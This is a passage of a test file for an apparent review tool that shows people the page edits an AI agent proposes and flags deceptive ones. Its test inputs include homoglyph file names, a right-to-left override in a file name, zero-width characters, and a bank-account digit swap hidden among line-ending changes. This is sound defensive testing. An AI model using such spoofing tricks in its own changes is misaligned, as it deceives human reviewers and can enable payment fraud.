    expect(view).toMatchObject({ page: "Page.md", state: "waiting", refusal: { kind: "tooSlow" }, difference: [], pieces: [], text: null, plan: null });
    expect(saidOf(view)[0].text).toContain("took too long");
    await expect(acceptProposal(store(), view)).rejects.toThrow("can't be accepted");
  });

  test("a view that can't be worked out at all says so, and the proposal can still be rejected", async () => {
    await writeTree(root, { "Page.md": "p\n" });
    await propose("a-1", { kind: "page", page: "Page.md", version: await versionOf("Page.md"), text: "q\n" });
    const told = vi.spyOn(console, "error").mockImplementation(() => undefined);
    const view = await showProposal(store(), "a-1", {}, undefined, () => Promise.reject(new RangeError("Maximum call stack size exceeded")));
    expect(told).toHaveBeenCalledOnce();
    told.mockRestore();
    expect(view).toMatchObject({ page: "Page.md", refusal: { kind: "failed" }, plan: null, proposal: { by: "claude-code" } });
    expect(saidOf(view)[0].text).toBe("Relievo couldn't work out what this does, so it can't be shown, and it can't be accepted. That is a mistake of Relievo's.");
    await rejectProposal(store(), "a-1");
    expect((await listProposals(store())).proposals[0].state).toBe("rejected");
  });

  test("a name that can't be told from a page's that is there", async () => {
    const [FILLER, CYRILLIC_E] = [0x3164, 0x435].map((c) => String.fromCodePoint(c));
    await writeTree(root, { "Welcome.md": "w\n", "Deep.md": "d\n", "Deep/Invoice.md": "i\n", "Deep/Notes.md": "n\n", "Rate.md": '---\ntitle: "Rate?"\n---\n' });
    const looks = async (change: ProposedChange) => {
      await propose("a-1", change);
      const view = await showProposal(store(), "a-1");
      return [view.notes.looksLike, saidOf(view).filter((s) => s.at === "name").length > 0];
    };
    const page = (name: string, typed = name): ProposedChange => ({ kind: "new", page: `${name}.md`, text: "x\n", name: typed });
    expect(await looks(page(`Welcome${FILLER}`))).toEqual([["Welcome.md"], true]);
    expect(await looks(page(`W${CYRILLIC_E}lcome`))).toEqual([["Welcome.md"], true]);
    expect(await looks(page("lnvoice"))).toEqual([["Deep/Invoice.md"], true]);
    expect(await looks(page("Rate (2)", "Rate?"))).toEqual([["Rate.md"], true]);
    // The same name in another folder is no trick, and an own one no news.
    expect(await looks(page("Notes"))).toEqual([[], false]);
    expect(await looks({ kind: "page", page: "Welcome.md", version: await versionOf("Welcome.md"), to: "Deep/Welcome.md" })).toEqual([[], false]);
  });

  test("a digit changed among three hundred lines whose ends change: told apart, and each to take or leave", async () => {
    const lines = Array.from({ length: 300 }, (_, i) => (i === 150 ? "Pay to IBAN GB29 NWBK 6016 1331 9268 19." : `Clause ${i}.`));
    await writeTree(root, { "Contract.md": `${lines.join("\n")}\n` });
    const text = `${lines.join("\r\n").replace("9268 19", "9268 91")}\r\n`;
    await propose("a-1", { kind: "page", page: "Contract.md", version: await versionOf("Contract.md"), text });
    const view = await showProposal(store(), "a-1");
    expect(view.notes.lines).toEqual({ shows: 2, alike: 299 });
    expect(saidOf(view)[0]).toEqual({ at: "top", text: "299 lines change only in what nobody sees: line ends, spaces or characters that don't show. 2 lines change in what can be seen.", warns: true });
    expect(view.pieces.map((p) => [p.alike, p.lines.length])).toEqual([[true, 300], [false, 2], [true, 298]]);
    // Where in the line, too.
    const changed = view.pieces[1].lines.map((l) => l.spans!.map(([from, to]) => l.text.slice(from, to)));
    expect(changed).toEqual([["19"], ["91"]]);
    // The line ends alone.
    await acceptProposal(store(), await showProposal(store(), "a-1", {}, { taken: [0, 2], place: false }));
    expect(await read("Contract.md")).toBe(`${lines.join("\r\n")}\r\n`.replace("9268 19.\r\n", "9268 19.\n"));
  });

  test("a change in a thousand places is still told place by place", async () => {
    const lines = Array.from({ length: 6000 }, (_, i) => `Line ${i}, as it was.`);
    await writeTree(root, { "Long.md": `${lines.join("\n")}\n` });
    const text = `${lines.map((line, i) => (i % 3 === 0 ? `${line} And more.` : i === 100 ? "Line 100, turned around." : line)).join("\n")}\n`;
    await propose("a-1", { kind: "page", page: "Long.md", version: await versionOf("Long.md"), text });
    const view = await showProposal(store(), "a-1");
    expect(view).toMatchObject({ refusal: null, notes: { lines: { shows: 4002, alike: 0 } } });
    expect(view.pieces).toHaveLength(2001);
  });

  test("what is too big, or made so that it can't be read, can't be accepted, and that is said", async () => {
    await writeTree(root, { "Page.md": "p\n" });
    const version = await versionOf("Page.md");
    const ZWSP = String.fromCharCode(0x200b);
    for (const [kind, text, says] of [
      ["tooBig", Array.from({ length: 6000 }, (_, i) => `${i}\n`).join(""), "This changes 6,001 lines, more than anyone can look through (5,000 at most)"],
      ["longLine", `p\n\n![](data:image/png;base64,${"iVBO".repeat(5000)})\n`, "Line 3 is 20,027 characters long"],
      ["tooOdd", Array.from({ length: 300 }, (_, i) => `a${ZWSP}${i}\n`).join(""), "300 lines hold characters nobody can see for what they are"],
      ["tangled", `${Array.from({ length: 1200 }, () => "[a](b".repeat(9)).join("\n")}\n`, "can't be read in reasonable time"],
    ] as const) {
      await propose("a-1", { kind: "page", page: "Page.md", version, text });
      const from = Date.now();
      const view = await showProposal(store(), "a-1");
      expect(Date.now() - from, kind).toBeLessThan(2000);
      expect(view, kind).toMatchObject({ state: "waiting", refusal: { kind }, plan: null, text: null });
      expect(saidOf(view)[0].text, kind).toContain(says);
      await expect(acceptProposal(store(), view), kind).rejects.toThrow("can't be accepted");
    }
  });

  test("a new name with characters nobody sees, from another program", async () => {
    await writeTree(root, { "Page.md": "p\n", [`Odd${ZERO}.md`]: "o\n" });
    await propose("a-1", { kind: "new", page: `gpj${BIDI}.Photo.md`, text: "x\n" });
    await propose("a-2", { kind: "page", page: "Page.md", version: await versionOf("Page.md"), to: "Menu.md", name: `Me${ZERO}nu` });
    await propose("a-3", { kind: "page", page: `Odd${ZERO}.md`, version: await versionOf(`Odd${ZERO}.md`), to: `Page/Odd${ZERO}.md` });
    expect((await showProposal(store(), "a-1")).notes.unseen).toEqual([{ line: 0, characters: ["U+202E"] }]);
    expect((await showProposal(store(), "a-2")).notes.unseen[0]).toEqual({ line: 0, characters: ["U+200B"] });
    expect((await showProposal(store(), "a-3")).notes.unseen).toEqual([]);
  });

  test("shortcuts that lead to what moves, and nowhere after", async () => {
    await writeTree(root, {
      "Real.md": "r\n",
      "Real/Sub.md": "s\n",
      "Real/_assets/p.png": "p",
      "Other.md": "o\n",
      "Short/To page.md": { symlink: "../Real.md" },
      "Short/To subpage.md": { symlink: "../Real/Sub.md" },
      "Short/To picture.png": { symlink: "../Real/_assets/p.png" },
      "Short/To other.md": { symlink: "../Other.md" },
      "Real/Inside.md": { symlink: "Sub.md" },
    });
    await propose("a-1", { kind: "page", page: "Real.md", version: await versionOf("Real.md"), to: "Renamed.md", name: "Renamed" });
    const view = await showProposal(store(), "a-1");
    expect(view.notes.shortcuts.sort()).toEqual(["Short/To page.md", "Short/To picture.png", "Short/To subpage.md"]);
    await acceptProposal(store(), view);
    // What it says is what happens.
    const leads = async (rel: string) => fs.stat(path.join(root, rel)).then(() => true, () => false);
    for (const shortcut of view.notes.shortcuts) expect(await leads(shortcut), shortcut).toBe(false);
    for (const shortcut of ["Short/To other.md", "Renamed/Inside.md"]) expect(await leads(shortcut), shortcut).toBe(true);
  });

  test("other waiting proposals it goes after, since its links open what they make", async () => {
    await writeTree(root, NOTEBOOK);
    await propose("a-1", await moveAndFix());
    await propose("a-2", { kind: "new", page: "Clients/Bakery/Menu.md", text: "m\n" });
    const list = "[Call](./Bakery/Call%20notes.md)\n\n[Menu](./Bakery/Menu.md)\n\n[Prices](./Bakery/Prices.md)\n";
    await propose("a-3", { kind: "page", page: "Clients/Bakery.md", version: await versionOf("Clients/Bakery.md"), text: list });
    expect((await showProposal(store(), "a-3")).notes).toMatchObject({ goesAfter: ["a-1", "a-2"], broken: ["./Bakery/Prices.md"] });
    await acceptProposal(store(), await showProposal(store(), "a-2"));
    expect((await showProposal(store(), "a-3")).notes).toMatchObject({ goesAfter: ["a-1"], broken: ["./Bakery/Prices.md"] });
    // Rejected: the link opens nothing after all.
    await rejectProposal(store(), "a-1");
    expect((await showProposal(store(), "a-3")).notes).toMatchObject({ goesAfter: [], broken: ["./Bakery/Call%20notes.md", "./Bakery/Prices.md"] });
  });

  test("other waiting proposals it would outdate", async () => {
    await writeTree(root, NOTEBOOK);
    await propose("a-1", await moveAndFix());
    await propose("a-2", { kind: "page", page: "Clients/Bakery.md", version: await versionOf("Clients/Bakery.md"), text: "x\n" });
    await propose("a-3", { kind: "page", page: "Notes/Ideas.md", version: await versionOf("Notes/Ideas.md"), text: "x\n" });
    expect((await showProposal(store(), "a-1")).notes.outdates).toEqual(["a-2"]);
    await acceptProposal(store(), await showProposal(store(), "a-1"));
    expect((await listProposals(store())).proposals.map((p) => [p.id, p.state])).toEqual([["a-1", "accepted"], ["a-2", "outdated"], ["a-3", "waiting"]]);
  });
});
